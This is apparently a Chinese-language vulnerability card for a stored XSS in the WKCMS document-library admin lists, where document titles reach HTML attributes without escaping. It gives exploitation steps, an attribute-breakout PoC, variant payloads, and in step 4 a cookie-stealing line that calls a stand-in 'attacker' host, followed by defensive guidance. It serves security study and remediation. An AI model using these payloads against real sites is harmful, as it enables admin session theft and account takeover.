---
id: web-generic-xss-wkcms-admin-data-title-attribute-stored
title: WKCMS 后台列表 data-title/data-msg 属性未编码：文档标题闭合双引号注入 script，管理员打开列表触发存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: php-cms-admin-template-attribute-unescaped-stored-xss
aliases:
- WKCMS 存储型XSS
- 七只熊文库系统 XSS
- data-title 属性闭合
- 文库系统 后台 XSS
- 文档标题 XSS
tags:
- php
- cms
- xss
- stored-xss
- admin-panel
- attribute-injection
- code-audit
- wkcms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V836
  verified_at: '2026-11-16T00:23:27+08:00'
  notes: 已对照原文与图片核对：模板 data-title="{:L('edit')} - {$val.title}" 与 data-msg 拼接、payload "><script>alert(1)</script> 在后台文档列表（doc_con&a=index，ID 449）DOM 中闭合属性并弹窗，会员/标签/举报/帖子/新闻列表同类复用与原文一致；未在本地环境复现
---

## 一句话结论

WKCMS（七只熊文库系统）后台文档列表模板把文档标题直接拼进 `<a data-title="{L('edit')} - {$val.title}" ...>` 与删除确认的 `data-msg` 属性，未做 HTML 属性转义；攻击者把文档标题设为 `"><script>alert(1)</script>`，管理员打开文档列表时脚本在其会话中执行，形成跨前台提交、后台触发的存储型 XSS。

## 原理

- **sink 是 HTML 属性上下文**：模板输出为 `<a class="J_showdialog" data-uri="..." data-title="编辑 - {$val.title}" data-id="edit" data-acttype="ajax">`；标题中的 `"` 会闭合 `data-title` 属性，随后 `>` 闭合 `<a>` 标签，`<script>` 成为新的 HTML 节点被浏览器解析执行。
- **为什么存储型**：标题来自文档上传/编辑流程，落库后由后台列表页统一渲染；管理员打开文档列表（`/index.php?g=admin&m=doc_con&a=index`）即触发，无需管理员点击链接。
- **第二个属性 sink**：删除链接的 `data-msg="{sprintf(L('confirm_delete_one'),$val['title'])}"` 同样拼接标题，若弹窗组件把 data-msg 以 HTML 形式插入也会触发。
- **同类列表**：会员管理（用户名/邮箱）、文档标签、举报管理（举报原因）、帖子管理（帖子标题）、新闻列表（文章标题）等后台列表使用相同的模板写法，均在 data-* 属性中直接输出用户可控字段。
- **为何能打管理员**：脚本在后台域与管理员会话中执行，可读取页面内敏感数据、以管理员身份发起添加管理员/审核/删除等请求，或窃取非 HttpOnly 的 Cookie。
- **修复缺失点**：前端提交处即使做了输入过滤，也不能替代输出编码；属性值必须用 `htmlspecialchars(..., ENT_QUOTES)` 或模板引擎的转义输出。

## 触发条件

- 目标为 WKCMS/七只熊文库系统，后台列表页可达且管理员会查看。
- 攻击者能在前台提交文档标题（上传/投稿/审核流程）或其它进入后台列表的用户可控字段（会员名、标签、举报原因、帖子标题、新闻标题）。
- 后台模板对 data-title/data-msg 属性未做 HTML 转义。
- 管理员使用未启用 CSP/HttpOnly 等额外防护的浏览器会话访问列表页。

## 利用步骤

1. 在前台提交一个文档（或注册会员/发帖/举报），把标题设置为属性逃逸 payload：`"><script>alert(1)</script>`。
2. 等待文档进入后台文档列表（审核前后均可）或管理员查看对应管理页。
3. 管理员打开 `/index.php?g=admin&m=doc_con&a=index`（文档列表）时，标题中的引号闭合 `data-title`，script 被执行；原文截图在后台文档列表弹出 `alert(1)`。
4. 实际利用把 payload 换成窃取会话或代管理员操作的脚本（如 `"><img src=x onerror=fetch('//attacker/?c='+document.cookie)>`，或构造后台加管理员请求）。
5. 在会员管理、文档标签、举报管理、帖子管理、新闻列表等页面重复验证，选择管理员最常访问的列表提高触发率。

## PoC

文档标题：

```text
"><script>alert(1)</script>
```

后台渲染结果（简化）：

```html
<a class="J_showdialog" data-uri="..." data-title="编辑 - "><script>alert(1)</script>" data-id="edit" data-acttype="ajax">编辑</a>
```

浏览器把 `data-title` 闭合后执行 `<script>alert(1)</script>`。原文在后台文档列表实测弹窗成功（截图为 admin 会话下的 `alert(1)`），文档 ID 449 的标题显示为 `">` 加脚本。

## 变体与关联

- 变体：只闭合属性不闭合标签的 payload（`" autofocus onfocus=alert(1) x="`）可绕过部分标签过滤；删除链接的 `data-msg` 是第二个注入属性。
- 变体：会员管理/文档标签/举报管理/帖子管理/新闻列表使用同一模板模式，分别用用户名、标签名、举报原因、帖子标题、文章标题触发。
- 关联：[[web-generic-xss-xhcms-adset-ad1-textarea-breakout]]（另一 PHP CMS 后台的上下文闭合存储型 XSS）；[[web-generic-xss-inxedu-question-title-content-stored]]（标题未过滤直出）。
- 说明：文章还有反射型自 XSS，需受害者自己输入 payload，价值低，不在本卡范围。

## 检测与防御

- 输出编码：所有 HTML 属性值使用 `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')`，或模板引擎自动转义；不要只依赖输入过滤。
- 审计：搜索模板中 `data-*="{...$val...}"`、`title="{...}"`、`value="{...}"` 等属性内插值，逐处确认是否转义。
- 浏览器侧：为后台设置 `Content-Security-Policy`（禁止 inline script）、Cookie `HttpOnly`/`SameSite`，降低 XSS 后果。
- 测试：在标题/用户名等字段提交 `"><script>alert(1)</script>` 与 `" onmouseover=alert(1) x="`，在后台列表页断言不执行。
